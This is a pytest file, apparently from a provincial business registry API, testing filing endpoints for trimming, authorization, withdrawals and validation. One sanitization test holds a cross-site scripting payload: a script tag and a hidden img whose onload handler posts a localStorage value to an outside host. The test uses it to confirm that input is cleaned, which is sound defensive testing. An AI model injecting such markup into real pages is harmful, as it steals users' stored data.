# Copyright © 2019 Province of British Columbia
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

"""Tests to assure the business-filing end-point.

Test-Suite to ensure that the /businesses endpoint is working as expected.
"""
import copy
import json
import random
from datetime import UTC, date, datetime, timedelta, timezone
from http import HTTPStatus
from typing import Final
from unittest.mock import patch

import datedelta
import pytest
from dateutil.parser import parse
from flask import current_app
from reportlab.lib.pagesizes import letter

from business_common.utils.legislation_datetime import LegislationDatetime
from business_model.models import (
    Address,
    Batch,
    Business,
    Filing,
    PartyRole,
    RegistrationBootstrap,
    Review,
    ReviewResult,
    ReviewStatus,
    User,
    UserRoles,
)
from legal_api.resources.v2.business.business_filings.business_filings import ListFilingResource
from legal_api.services import flags
from legal_api.services.authz import (
    BASIC_USER,
    COLIN_SVC_ROLE,
    CONTACT_CENTRE_STAFF_ROLE,
    MAXIMUS_STAFF_ROLE,
    PUBLIC_USER,
    SBC_FINANCE_STAFF_ROLE,
    SBC_STAFF_ROLE,
    STAFF_ROLE,
    SYSTEM_ROLE,
)
from legal_api.services.bootstrap import RegistrationBootstrapService
from registry_schemas.example_data import (
    ALTERATION_FILING_TEMPLATE,
    AMALGAMATION_APPLICATION,
    ANNUAL_REPORT,
    CHANGE_OF_ADDRESS,
    CHANGE_OF_DIRECTORS,
    CHANGE_OF_LIQUIDATORS,
    CHANGE_OF_OFFICERS,
    CHANGE_OF_RECEIVERS,
    CONTINUATION_IN,
    CONTINUATION_IN_FILING_TEMPLATE,
    CONTINUATION_OUT,
    CORRECTION_AR,
    CORRECTION_INCORPORATION,
    CP_SPECIAL_RESOLUTION_TEMPLATE,
    DISSOLUTION,
    FILING_HEADER,
    FILING_TEMPLATE,
    INCORPORATION,
    INCORPORATION_FILING_TEMPLATE,
    PUT_BACK_OFF,
    NOTICE_OF_WITHDRAWAL as SCHEMA_NOTICE_OF_WITHDRAWAL,
    REGISTRATION,
    RESTORATION,
    SPECIAL_RESOLUTION,
    TRANSITION_FILING_TEMPLATE,
    get_filing_template,
)
from registry_schemas.example_data.schema_data import COURT_ORDER_FILING_TEMPLATE, RESTORATION
from tests import integration_payment
from tests.unit.models import (  # noqa:E501,I001
    factory_batch,
    factory_batch_processing,
    factory_business,
    factory_business_mailing_address,
    factory_completed_filing,
    factory_filing,
    factory_party_role,
    factory_pending_filing,
    factory_user,
)
from tests.unit.services.utils import create_header, hold_agm_extension_after_payment, mock_new_feature, mock_sandbox


def test_trim_strings_whitespace_only_becomes_empty():
    """Assert that a whitespace-only string is trimmed down to an empty string."""
    data = {'field': '     '}
    ListFilingResource._trim_strings(data)
    assert data['field'] == ''


def test_trim_strings_various_whitespace_characters():
    """Assert tabs, newlines, and mixed whitespace are all stripped, not just spaces."""
    data = {'field': '\t\n  value with internal space  \n\t'}
    ListFilingResource._trim_strings(data)
    assert data['field'] == 'value with internal space'


def test_trim_strings_empty_dict_and_list_untouched():
    """Assert empty containers don't error and are left as empty containers."""
    data = {'a': {}, 'b': [], 'c': '  x  '}
    ListFilingResource._trim_strings(data)
    assert data == {'a': {}, 'b': [], 'c': 'x'}


def test_trim_strings_is_idempotent():
    """Assert running trim twice on the same data produces the same result."""
    data = {'a': '  x  ', 'b': {'c': [' y ', ' z ']}}
    ListFilingResource._trim_strings(data)
    first_pass = copy.deepcopy(data)
    ListFilingResource._trim_strings(data)
    assert data == first_pass


def test_trim_strings_returns_same_object_reference():
    """Assert the function mutates in place and returns the same object (not a copy)."""
    data = {'a': '  x  '}
    result = ListFilingResource._trim_strings(data)
    assert result is data


def test_post_ar_trims_padded_routing_slip_number(session, client, jwt):
    """Assert that a routingSlipNumber padded with whitespace is trimmed before validation,
    so it passes even though the padded (untrimmed) length would exceed the schema limit."""
    identifier = 'CP7654321'
    factory_business(identifier,
                     founding_date=(datetime.now(UTC) - datedelta.datedelta(years=2)),
                     last_ar_date=datetime(datetime.now(UTC).year - 1, 4, 20).date())

    ar = copy.deepcopy(ANNUAL_REPORT)
    ar['filing']['business'] = {'identifier': identifier}
    annual_report_date = datetime(datetime.now(UTC).year, 2, 20).date()
    if annual_report_date > LegislationDatetime.now().date():
        annual_report_date = LegislationDatetime.now().date()
    ar['filing']['annualReport']['annualReportDate'] = annual_report_date.isoformat()
    ar['filing']['annualReport']['annualGeneralMeetingDate'] = datetime.now(UTC).date().isoformat()
    ar['filing']['header']['routingSlipNumber'] = '    123131332    '

    rv = client.post(f'/api/v2/businesses/{identifier}/filings?only_validate=true',
                     json=ar,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )

    assert rv.status_code == HTTPStatus.OK
    assert not rv.json.get('errors')


def test_post_change_of_directors_with_whitespace_trimmed(session, client, jwt):
    """Assert that whitespace padding in nested officer/address fields is trimmed
    before the changeOfDirectors filing is validated and saved."""
    identifier = 'CP7654321'
    factory_business(identifier)

    cod = get_filing_template('changeOfDirectors', identifier)
    cod['filing']['changeOfDirectors'] = copy.deepcopy(CHANGE_OF_DIRECTORS)
    cod['filing']['changeOfDirectors']['directors'][0]['officer']['firstName'] = '  Peter  '
    cod['filing']['changeOfDirectors']['directors'][0]['officer']['lastName'] = '  Griffin  '
    cod['filing']['changeOfDirectors']['directors'][0]['deliveryAddress']['postalCode'] = '  H0H0H0  '
    cod['filing']['changeOfDirectors']['directors'][1]['title'] = '  Treasurer  '

    rv = client.post(f'/api/v2/businesses/{identifier}/filings?draft=true',
                     json=cod,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )

    assert rv.status_code == HTTPStatus.CREATED
    directors = rv.json['filing']['changeOfDirectors']['directors']
    assert directors[0]['officer']['firstName'] == 'Peter'
    assert directors[0]['officer']['lastName'] == 'Griffin'
    assert directors[0]['deliveryAddress']['postalCode'] == 'H0H0H0'
    assert directors[1]['title'] == 'Treasurer'
    assert directors[0]['cessationDate'] is None
    assert directors[1]['cessationDate'] is None


def test_post_ar_preserves_numeric_and_boolean_types(session, client, jwt):
    """Assert numbers/booleans in the filing json aren't coerced to strings or otherwise altered."""
    identifier = 'CP7654321'
    factory_business(identifier)

    ar = copy.deepcopy(ANNUAL_REPORT)
    ar['filing']['business'] = {'identifier': identifier}
    ar['filing']['header']['priority'] = True
    ar['filing']['header']['waiveFees'] = False

    rv = client.post(f'/api/v2/businesses/{identifier}/filings?draft=true',
                     json=ar,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )

    assert rv.status_code == HTTPStatus.CREATED
    assert rv.json['filing']['header']['priority'] is True
    assert rv.json['filing']['header']['waiveFees'] is False


@pytest.mark.parametrize(
    'legal_type, filing_type, filing_json',
    [
        ('BEN', 'incorporationApplication', INCORPORATION),
        ('CBEN', 'continuationIn', CONTINUATION_IN),
        ('BC', 'amalgamationApplication', AMALGAMATION_APPLICATION),
        ('SP', 'registration', REGISTRATION),
    ]
)
def test_get_temp_business_filing(session, client, jwt, legal_type, filing_type, filing_json):
    """Assert that the business info cannot be received in a valid JSONSchema format."""
    #
    # setup
    identifier = 'Tb31yQIuBw'
    temp_reg = RegistrationBootstrap()
    temp_reg._identifier = identifier
    temp_reg.save()
    json_data = copy.deepcopy(FILING_HEADER)
    json_data['filing']['header']['name'] = filing_type
    json_data['filing']['business'] = {'identifier': identifier}
    filing_json = copy.deepcopy(filing_json)
    filing_json['nameRequest']['legalType'] = legal_type
    json_data['filing'][filing_type] = filing_json
    filings = factory_pending_filing(None, json_data)
    filings.temp_reg = identifier
    filings.save()

    #
    # test
    rv = client.get(f'/api/v2/businesses/{identifier}/filings',
                    headers=create_header(jwt, [STAFF_ROLE], identifier))

    #
    # validate
    assert rv.status_code == HTTPStatus.OK
    assert rv.json['filing']['header']['name'] == filing_type
    assert rv.json['filing'][filing_type] == filing_json


def test_get_completed_temp_business_filing_public_user(app, session, client, requests_mock, jwt, monkeypatch):
    """Assert a public user can still read a bootstrap filing by temp identifier after the business is created."""
    mock_new_feature(monkeypatch, 'authV2Filing', True)

    temp_identifier = 'Tb31yQIuBw'
    temp_reg = RegistrationBootstrap()
    temp_reg._identifier = temp_identifier
    temp_reg.save()
    business = factory_business('BC1234567', entity_type='BEN')
    json_data = copy.deepcopy(FILING_HEADER)
    json_data['filing']['header']['name'] = 'incorporationApplication'
    json_data['filing']['business'] = {'identifier': business.identifier}
    json_data['filing']['incorporationApplication'] = copy.deepcopy(INCORPORATION)
    filing = factory_completed_filing(business, json_data)
    filing.temp_reg = temp_identifier
    filing.save()

    # auth has moved the affiliation from the temp identifier to the business
    auth_url = app.config.get('AUTH_SVC_URL')
    requests_mock.get(f'{auth_url}/entities/{temp_identifier}/authorizations', json={'roles': []})
    requests_mock.get(f'{auth_url}/entities/{business.identifier}/authorizations', json={'roles': ['view']})

    rv = client.get(f'/api/v2/businesses/{temp_identifier}/filings',
                    headers=create_header(jwt, [PUBLIC_USER], temp_identifier))

    assert rv.status_code == HTTPStatus.OK
    assert rv.json['filing']['header']['name'] == 'incorporationApplication'
    assert rv.json['filing']['business']['identifier'] == business.identifier


@pytest.mark.parametrize('test_name, is_temp_reg, gate_on, expected', [
    ('business filing', False, True, HTTPStatus.FORBIDDEN),
    ('business filing with the gate off', False, False, HTTPStatus.OK),
    ('bootstrap filing', True, True, HTTPStatus.FORBIDDEN),
])
def test_get_filing_without_view_access(app, session, client, requests_mock, jwt, monkeypatch,
                                        test_name, is_temp_reg, gate_on, expected):
    """Assert a logged in user without view access gets 403 (not 401) for a single filing when authV2Filing is on."""
    mock_new_feature(monkeypatch, 'authV2Filing', gate_on)

    if is_temp_reg:
        identifier = 'Tb31yQIuBw'
        temp_reg = RegistrationBootstrap()
        temp_reg._identifier = identifier
        temp_reg.save()
        json_data = copy.deepcopy(FILING_HEADER)
        json_data['filing']['header']['name'] = 'incorporationApplication'
        del json_data['filing']['business']
        json_data['filing']['incorporationApplication'] = copy.deepcopy(INCORPORATION)
        filing = factory_pending_filing(None, json_data)
        filing.temp_reg = identifier
        filing.save()
        url = f'/api/v2/businesses/{identifier}/filings'
    else:
        identifier = 'CP7654321'
        business = factory_business(identifier)
        filing = factory_completed_filing(business, copy.deepcopy(ANNUAL_REPORT))
        url = f'/api/v2/businesses/{identifier}/filings/{filing.id}'

    requests_mock.get(f"{app.config.get('AUTH_SVC_URL')}/entities/{identifier}/authorizations", json={'roles': []})

    rv = client.get(url, headers=create_header(jwt, [PUBLIC_USER], identifier))

    assert rv.status_code == expected
    if expected == HTTPStatus.FORBIDDEN:
        assert rv.json['message'] == f'You are not authorized to view filing {identifier}.'


def test_get_filings_tramway_uses_ledger_listing(session, client, jwt, mocker):
    """Assert real tramway numbers use ledger listing, not the temp-reg path."""
    identifier = 'TMY0000008'
    # TMY identifiers don't pass the standard CP/BC/FM validate_identifier check.
    # Use a valid placeholder then set _identifier directly.
    b = factory_business('CP0000003', entity_type='TMY')
    b._identifier = identifier
    b.save()
    mock_ledger = mocker.patch(
        'legal_api.resources.v2.business.business_filings.business_filings.ListFilingResource.get_ledger_listing',
        return_value=({'filings': []}, HTTPStatus.OK))
    mock_single = mocker.patch(
        'legal_api.resources.v2.business.business_filings.business_filings.ListFilingResource.get_single_filing')

    rv = client.get(f'/api/v2/businesses/{identifier}/filings',
                    headers=create_header(jwt, [STAFF_ROLE], identifier))

    assert rv.status_code == HTTPStatus.OK
    mock_ledger.assert_called_once()
    mock_single.assert_not_called()


def test_get_filings_temp_tmy_prefix_uses_single_filing(session, client, jwt, mocker):
    """Assert temps that start with TMY still use the temp-reg filing path."""
    identifier = 'TMYHLpcaq7'
    mock_ledger = mocker.patch(
        'legal_api.resources.v2.business.business_filings.business_filings.ListFilingResource.get_ledger_listing')
    mock_single = mocker.patch(
        'legal_api.resources.v2.business.business_filings.business_filings.ListFilingResource.get_single_filing',
        return_value=({'filing': {}}, HTTPStatus.OK))

    rv = client.get(f'/api/v2/businesses/{identifier}/filings',
                    headers=create_header(jwt, [STAFF_ROLE], identifier))

    assert rv.status_code == HTTPStatus.OK
    mock_single.assert_called_once_with(identifier, None)
    mock_ledger.assert_not_called()


@pytest.mark.parametrize(
    'jwt_role, expected',
    [
        (UserRoles.staff, 'staff-person'),
        (UserRoles.public_user, 'Registry Staff'),
    ]
)
def test_get_withdrawn_temp_business_filing(app, session, client, requests_mock, jwt, jwt_role, expected):
    """Assert that a withdrawn FE temp business returns the filing with the NoW embedded once available."""
    user = factory_user('idir/staff-person')

    # set-up withdrawn boostrap FE filing
    today = datetime.now(UTC).date()
    future_effective_date = today + timedelta(days=5)
    future_effective_date = future_effective_date.isoformat()

    identifier = 'Tb31yQIuBw'
    temp_reg = RegistrationBootstrap()
    temp_reg._identifier = identifier
    temp_reg.save()
    json_data = copy.deepcopy(FILING_HEADER)
    json_data['filing']['header']['name'] = 'incorporationApplication'
    del json_data['filing']['business']
    new_bus_filing_json = copy.deepcopy(INCORPORATION)
    new_bus_filing_json['nameRequest']['legalType'] = 'BC'
    json_data['filing']['incorporationApplication'] = new_bus_filing_json
    new_business_filing = factory_pending_filing(None, json_data)
    new_business_filing.temp_reg = identifier
    new_business_filing.effective_date = future_effective_date
    new_business_filing.payment_completion_date = datetime.now(UTC).isoformat()
    new_business_filing._status = Filing.Status.PAID.value
    new_business_filing.skip_status_listener = True
    new_business_filing.save()
    withdrawn_filing_id = new_business_filing.id

    # set-up notice of withdrawal filing
    now_json_data = copy.deepcopy(FILING_HEADER)
    now_json_data['filing']['header']['name'] = 'noticeOfWithdrawal'
    del now_json_data['filing']['business']
    now_json_data['filing']['business'] = {
        "identifier": identifier,
        "legalType": 'BC'
    }
    now_json_data['filing']['noticeOfWithdrawal'] = copy.deepcopy(SCHEMA_NOTICE_OF_WITHDRAWAL)
    now_json_data['filing']['noticeOfWithdrawal']['filingId'] = withdrawn_filing_id
    del now_json_data['filing']['header']['filingId']
    now_filing = factory_filing(None, now_json_data)
    now_filing.withdrawn_filing_id = withdrawn_filing_id
    now_filing.submitter_id = user.id
    user.login_source = 'IDIR'
    user.save()
    now_filing.submitter_roles = None
    now_filing.save()
    new_business_filing.withdrawal_pending = True
    new_business_filing.save()

    # fetch filings once the NoW has been submitted
    rv = client.get(f'/api/v2/businesses/{identifier}/filings',
                    headers=create_header(jwt, [STAFF_ROLE], identifier))

    # validate that the NoW is embedded in the withdrawn filing
    assert 'noticeOfWithdrawal' in rv.json['filing']

    # withdraw bootstrap filing
    new_business_filing._status = Filing.Status.WITHDRAWN.value
    new_business_filing.withdrawal_pending = False
    new_business_filing.save()

    if jwt_role == UserRoles.public_user:        
        # mock response from auth to give view access
        requests_mock.get(f"{app.config.get('AUTH_SVC_URL')}/entities/{identifier}/authorizations", json={'roles': ['view']})

    # fetch filings after the bootstrap filing has been withdrawn
    rv = client.get(f'/api/v2/businesses/{identifier}/filings',
                    headers=create_header(jwt, [jwt_role], identifier))

    # validate that the NoW is still embedded in the withdrawn filing
    assert 'noticeOfWithdrawal' in rv.json['filing']
    assert rv.json['filing']['noticeOfWithdrawal'] is not None
    assert rv.json['filing']['noticeOfWithdrawal']['filing']['header']['submitter'] == expected


def test_get_filing_not_found(session, client, jwt):
    """Assert that the request fails if the filing ID doesn't match an existing filing."""
    rv = client.get('/api/v2/businesses/filings/search/99999',
                    headers=create_header(jwt, [STAFF_ROLE]))

    assert rv.status_code == HTTPStatus.NOT_FOUND
    assert rv.json == {'message': 'Filing with ID 99999 not found.'}


def test_get_filing_valid_filing_id(session, client, jwt):
    """Assert that a valid filing ID returns the correct filing."""

    identifier = 'CP7654321'
    b = factory_business(identifier)

    filing_data = copy.deepcopy(ANNUAL_REPORT)
    filing = factory_filing(b, filing_data)

    rv = client.get(f'/api/v2/businesses/filings/search/{filing.id}',
                    headers=create_header(jwt, [STAFF_ROLE]))

    assert rv.status_code == HTTPStatus.OK
    assert 'filing' in rv.json
    assert rv.json['filing']['annualReport'] == ANNUAL_REPORT['filing']['annualReport']
    assert rv.json['filing']['business'] == ANNUAL_REPORT['filing']['business']


def test_get_one_business_filing_by_id(session, client, jwt):
    """Assert that the business info cannot be received in a valid JSONSchema format."""
    identifier = 'CP7654321'
    b = factory_business(identifier)
    filings = factory_filing(b, ANNUAL_REPORT)

    rv = client.get(f'/api/v2/businesses/{identifier}/filings/{filings.id}',
                    headers=create_header(jwt, [STAFF_ROLE], identifier))

    assert rv.status_code == HTTPStatus.OK
    assert rv.json['filing']['annualReport'] == ANNUAL_REPORT['filing']['annualReport']
    assert rv.json['filing']['business'] == ANNUAL_REPORT['filing']['business']


def test_get_one_business_filing_by_id_raw_json(session, client, jwt):
    """Assert that the raw json originally submitted is returned."""
    identifier = 'CP7654321'
    b = factory_business(identifier)
    filings = factory_filing(b, ANNUAL_REPORT)

    rv = client.get(f'/api/v2/businesses/{identifier}/filings/{filings.id}?original=true',
                    headers=create_header(jwt, [STAFF_ROLE], identifier))

    assert rv.status_code == HTTPStatus.OK
    assert rv.json['filing']['annualReport'] == ANNUAL_REPORT['filing']['annualReport']
    assert rv.json['filing']['business'] == ANNUAL_REPORT['filing']['business']


@pytest.mark.parametrize('test_name, url_identifier, is_state_filing, expected', [
    ('own_filing', 'CP7654321', False, HTTPStatus.OK),
    ('other_business', 'CP1111111', False, HTTPStatus.NOT_FOUND),
    ('other_business_state_filing', 'CP1111111', True, HTTPStatus.OK),
    ('unknown_business', 'CP9999999', False, HTTPStatus.NOT_FOUND),
])
def test_get_public_filing_scoped_to_business(session, client, jwt, test_name, url_identifier, is_state_filing,
                                              expected):
    """Assert that ?public=true only returns a filing of the business in the URL, or its state filing."""
    filing = factory_filing(factory_business('CP7654321'), ANNUAL_REPORT)
    other_business = factory_business('CP1111111')
    if is_state_filing:
        other_business.state_filing_id = filing.id
        other_business.save()

    rv = client.get(f'/api/v2/businesses/{url_identifier}/filings/{filing.id}?public=true',
                    headers=create_header(jwt, [PUBLIC_USER], url_identifier))

    assert rv.status_code == expected


@pytest.mark.parametrize(
    'test_name, filing_name, filing',
    [
        ('Annual Report', 'annualReport', ANNUAL_REPORT),
        ('Dissolution', 'dissolution', DISSOLUTION),
        ('Contintuation Out', 'continuationOut', CONTINUATION_OUT),
        ('Resoration', 'restoration', RESTORATION),
        ('Put back off', 'putBackOff', PUT_BACK_OFF),
    ]
)
def test_get_one_business_filing_by_id_public_json(session, client, jwt, test_name, filing_name, filing):
    """Assert that the raw json originally submitted is returned."""
    identifier = 'CP7654321'
    b = factory_business(identifier)
    filing_json = copy.deepcopy(FILING_TEMPLATE)
    filing_json['filing'].pop('business')
    if filing_name not in filing.get('filing', {}):
        filing_json['filing'][filing_name] = copy.deepcopy(filing)
    else:
        filing_json['filing'][filing_name] = copy.deepcopy(filing['filing'][filing_name])

    filing_json['filing']['header']['name'] = filing_name

    filing = factory_filing(b, filing_json)
    expected_expiry_date = (datetime.now()).isoformat()
    expected_reason = 'Limited Restoration Expired'
    if filing_name == 'putBackOff':
        # Filer adds these values into the meta_data so we need to do this manually here as part of the setup
        filing._meta_data = json.loads(json.dumps(
            {
                filing_name: {
                    'expiryDate': expected_expiry_date,
                    'reason': expected_reason
                }
            }))
        filing.save()
    expected_dissolution_date = '2023-01-19'
    if filing_name == 'dissolution':
        # Filer adds this value into the meta_data so we need to do this manually here as part of the setup
        filing._meta_data = json.loads(json.dumps(
            {
                filing_name: {
                    'dissolutionDate': expected_dissolution_date
                }
            }))
        filing.save()

    rv = client.get(f'/api/v2/businesses/{identifier}/filings/{filing.id}?public=true',
                    headers=create_header(jwt, [PUBLIC_USER], identifier))

    assert rv.status_code == HTTPStatus.OK
    assert rv.json['filing']['header']['name'] == filing_name
    assert rv.json['filing']['header'].get('effectiveDate') is not None
    assert rv.json['filing'].get(filing_name) is not None
    if filing_json['filing'][filing_name].get('type'):
        assert rv.json['filing'][filing_name].get('type') is not None
    if filing_name == 'putBackOff':
        assert rv.json['filing'][filing_name].get('reason') == expected_reason
        assert rv.json['filing'][filing_name].get('expiryDate') == expected_expiry_date
    if filing_name == 'dissolution':
        assert rv.json['filing'][filing_name].get('dissolutionDate') == expected_dissolution_date

    assert not any([key for key in rv.json['filing'] if key not in ['header', filing_name]])
    assert not any([key for key in rv.json['filing']['header'] if key not in ['name', 'effectiveDate']])
    assert not any(
        [key for key in rv.json['filing'][filing_name] if key not in ['expiryDate', 'type', 'reason', 'dissolutionDate']])


def test_get_404_when_business_invalid_filing_id(session, client, jwt):
    """Assert that the business info cannot be received in a valid JSONSchema format."""
    identifier = 'CP7654321'
    b = factory_business(identifier)
    filings = factory_filing(b, ANNUAL_REPORT)

    print('test_get_one_business_filing - filing:', filings)

    print(f'/api/v2/businesses/{identifier}/filings/{filings.id}')

    rv = client.get(f'/api/v2/businesses/{identifier}/filings/{filings.id + 1}',
                    headers=create_header(jwt, [STAFF_ROLE], identifier))

    assert rv.status_code == HTTPStatus.NOT_FOUND
    assert rv.json == {'message': f'{identifier} no filings found'}


def test_get_empty_filings_with_invalid_business(session, client, jwt):
    """Assert that a filing cannot be created against non-existent business."""
    identifier = 'CP7654321'
    filings_id = 1

    rv = client.get(f'/api/v2/businesses/{identifier}/filings/{filings_id}',
                    headers=create_header(jwt, [STAFF_ROLE], identifier))

    assert rv.status_code == HTTPStatus.NOT_FOUND


def test_post_fail_if_given_filing_id(session, client, jwt):
    """Assert that a filing cannot be created against a given filing_id."""
    identifier = 'CP7654321'
    b = factory_business(identifier)
    filings = factory_filing(b, ANNUAL_REPORT)

    rv = client.post(f'/api/v2/businesses/{identifier}/filings/{filings.id}',
                     json=ANNUAL_REPORT,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )

    assert rv.status_code == HTTPStatus.FORBIDDEN
    assert rv.json['errors'][0] == {'message':
                                    f'Illegal to attempt to create a duplicate filing for {identifier}.'}


def test_post_filing_business_identifier(session, client, jwt):
    """Assert that a filing requires a matching business identifier specified."""
    identifier = 'CP7654321'
    filing = copy.deepcopy(ANNUAL_REPORT)
    filing['filing']['business']['identifier'] = 'BC1234567'
    rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                     json=filing,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )

    assert rv.status_code == HTTPStatus.BAD_REQUEST
    assert rv.json['errors'][0] == {'message': 'filing/business/identifier does not equal the identifier in the request path.'}


def test_post_empty_annual_report_to_a_business(session, client, jwt):
    """Assert that an empty filing cannot be posted."""
    identifier = 'CP7654321'
    factory_business(identifier)

    rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                     json=None,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )

    assert rv.status_code in (HTTPStatus.BAD_REQUEST, HTTPStatus.UNSUPPORTED_MEDIA_TYPE)

    if rv.status_code == HTTPStatus.UNSUPPORTED_MEDIA_TYPE:
        assert rv.json == {"detail": "Unsupported media type '' in request. 'application/json' is required."}

    if rv.status_code == HTTPStatus.BAD_REQUEST:
        assert rv.json['errors'][0] == {'message': f'No filing json data in body of post for {identifier}.'}


def test_post_authorized_draft_ar(session, client, jwt):
    """Assert that a unpaid filing can be posted."""
    identifier = 'CP7654321'
    factory_business(identifier)
    data = get_filing_template('annualReport', identifier)
    rv = client.post(f'/api/v2/businesses/{identifier}/filings?draft=true',
                     json=data,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )

    assert rv.status_code == HTTPStatus.CREATED


def test_post_not_authorized_draft_ar(
    app, session, client, jwt, requests_mock, authorized_business_filing_user
):
    """Assert that a unpaid filing can be posted."""
    identifier = 'CP7654321'
    factory_business(identifier)
    requests_mock.get(f"{app.config.get('AUTH_SVC_URL')}/entities/{identifier}/authorizations", json={'roles': []})
    data = get_filing_template('annualReport', identifier)
    rv = client.post(f'/api/v2/businesses/{identifier}/filings?draft=true',
                     json=data,
                     headers=create_header(jwt, [BASIC_USER], 'WRONGUSER')
                     )

    assert rv.status_code == HTTPStatus.FORBIDDEN


def test_post_not_allowed_historical(
    app, session, client, jwt, requests_mock, authorized_business_filing_user
):
    """Assert that a filing is not allowed for historical business."""
    identifier = 'CP7654321'
    factory_business(identifier, state=Business.State.HISTORICAL)
    requests_mock.get(f"{app.config.get('AUTH_SVC_URL')}/entities/{identifier}/authorizations", json={'roles': []})
    data = get_filing_template('annualReport', identifier)
    rv = client.post(f'/api/v2/businesses/{identifier}/filings',
                     json=data,
                     headers=create_header(jwt, [BASIC_USER], 'WRONGUSER')
                     )

    assert rv.status_code == HTTPStatus.FORBIDDEN


def test_post_allowed_historical(session, client, jwt):
    """Assert that a filing is allowed for historical business."""
    identifier = 'BC7654321'
    factory_business(identifier, state=Business.State.HISTORICAL)
    co = get_filing_template('courtOrder', identifier)
    rv = client.post(f'/api/v2/businesses/{identifier}/filings?draft=true',
                     json=co,
                     headers=create_header(jwt, [STAFF_ROLE], 'user')
                     )

    assert rv.status_code == HTTPStatus.CREATED


@pytest.mark.parametrize('filing_status', [Filing.Status.DRAFT.value, Filing.Status.PENDING.value])
def test_post_court_order_not_allowed_with_incomplete_correction(session, client, jwt, monkeypatch, filing_status):
    """Assert that courtOrder is not allowed when business has an incomplete correction filing."""
    monkeypatch.setattr('legal_api.services.authz.staff_draft_bypass_flag_value', list)
    identifier = 'BC7654321'
    business = factory_business(identifier, state=Business.State.ACTIVE)
    correction_data = copy.deepcopy(CORRECTION_AR)
    correction_data['filing']['header']['name'] = 'correction'
    filing = factory_filing(business, correction_data)
    filing.skip_status_listener = True
    filing._status = filing_status
    filing._filing_type = 'correction'
    filing.save()

    co = get_filing_template('courtOrder', identifier)
    rv = client.post(f'/api/v2/businesses/{identifier}/filings?draft=true',
                     json=co,
                     headers=create_header(jwt, [STAFF_ROLE], 'user')
                     )

    assert rv.status_code == HTTPStatus.FORBIDDEN


def test_special_resolution_sanitation(session, client, jwt):
    """Assert that script tags can't be passed into special resolution resolution field."""
    identifier = 'CP7654399'
    factory_business(identifier, state=Business.State.ACTIVE)

    data = get_filing_template('specialResolution', identifier)
    data['filing']['specialResolution'] = copy.deepcopy(SPECIAL_RESOLUTION)
    data['filing']['specialResolution']['resolution'] = """
        <p>Hello this is great</p><script>alert("hello")</script>
        <img
            src="https://www.google.ca"
            style="display:none"
            onload="fetch('https://www.google.ca', {method: 'POST', body: localStorage.getItem('rfdsfds432432423423')})"
        >
        """
    rv = client.post(f'/api/v2/businesses/{identifier}/filings?draft=true',
                     json=data,
                     headers=create_header(jwt, [STAFF_ROLE], 'user')
                     )
    assert rv.status_code == HTTPStatus.CREATED
    assert rv.json['filing']['specialResolution']['resolution'] == '<p>Hello this is great</p> '


def test_post_draft_ar(session, client, jwt):
    """Assert that a unpaid filing can be posted."""
    identifier = 'CP7654321'
    factory_business(identifier)

    ar = copy.deepcopy(ANNUAL_REPORT)
    ar['filing']['business'] = {'identifier': identifier}
    rv = client.post(f'/api/v2/businesses/{identifier}/filings?draft=true',
                     json=ar,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )

    assert rv.status_code == HTTPStatus.CREATED
    assert not rv.json['filing']['header'].get('paymentToken')
    assert rv.json['filing']['header']['filingId']


def test_post_only_validate_ar(session, client, jwt):
    """Assert that a unpaid filing can be posted."""
    identifier = 'CP7654321'
    factory_business(identifier,
                     founding_date=(datetime.now(UTC) - datedelta.datedelta(years=2)),
                     last_ar_date=datetime(datetime.now(UTC).year - 1, 4, 20).date())

    ar = copy.deepcopy(ANNUAL_REPORT)
    ar['filing']['business']['identifier'] = identifier
    annual_report_date = datetime(datetime.now(UTC).year, 2, 20).date()
    if annual_report_date > LegislationDatetime.now().date():
        annual_report_date = LegislationDatetime.now().date()
    ar['filing']['annualReport']['annualReportDate'] = annual_report_date.isoformat()
    ar['filing']['annualReport']['annualGeneralMeetingDate'] = datetime.now(UTC).date().isoformat()

    rv = client.post(f'/api/v2/businesses/{identifier}/filings?only_validate=true',
                     json=ar,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )

    assert rv.status_code == HTTPStatus.OK
    assert not rv.json.get('errors')


def test_post_validate_ar_using_last_ar_date(session, client, jwt):
    """Assert that a unpaid filing can be posted."""
    identifier = 'CP7654321'
    factory_business(identifier,
                     last_ar_date=datetime(datetime.now(UTC).year - 1, 4, 20).date(),
                     founding_date=(datetime.now(UTC) - datedelta.datedelta(years=2))  # founding date = 2 years ago
                     )
    ar = copy.deepcopy(ANNUAL_REPORT)
    ar['filing']['business']['identifier'] = identifier
    annual_report_date = datetime(datetime.now(UTC).year, 2, 20).date()
    if annual_report_date > LegislationDatetime.now().date():
        annual_report_date = LegislationDatetime.now().date()
    ar['filing']['annualReport']['annualReportDate'] = annual_report_date.isoformat()
    ar['filing']['annualReport']['annualGeneralMeetingDate'] = datetime.now(UTC).date().isoformat()

    rv = client.post(f'/api/v2/businesses/{identifier}/filings?only_validate=true',
                     json=ar,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )

    assert rv.status_code == HTTPStatus.OK
    assert not rv.json.get('errors')


def test_validate_filing_json_for_filing_type(session, client, jwt):
    """Assert that filing type is in filing json."""
    import copy
    identifier = 'CP7654321'
    factory_business(identifier)

    ar = copy.deepcopy(ANNUAL_REPORT)
    ar['filing']['header'].pop('name')

    rv = client.post(f'/api/v2/businesses/{identifier}/filings?only_validate=true',
                     json=ar,
                     headers=create_header(jwt, [STAFF_ROLE], identifier)
                     )

    assert rv.status_code == HTTPStatus.BAD_REQUEST
    assert rv.json.get('errors')
    assert rv.json['errors'][0] == {'message': 'filing/header/name is a required property'}


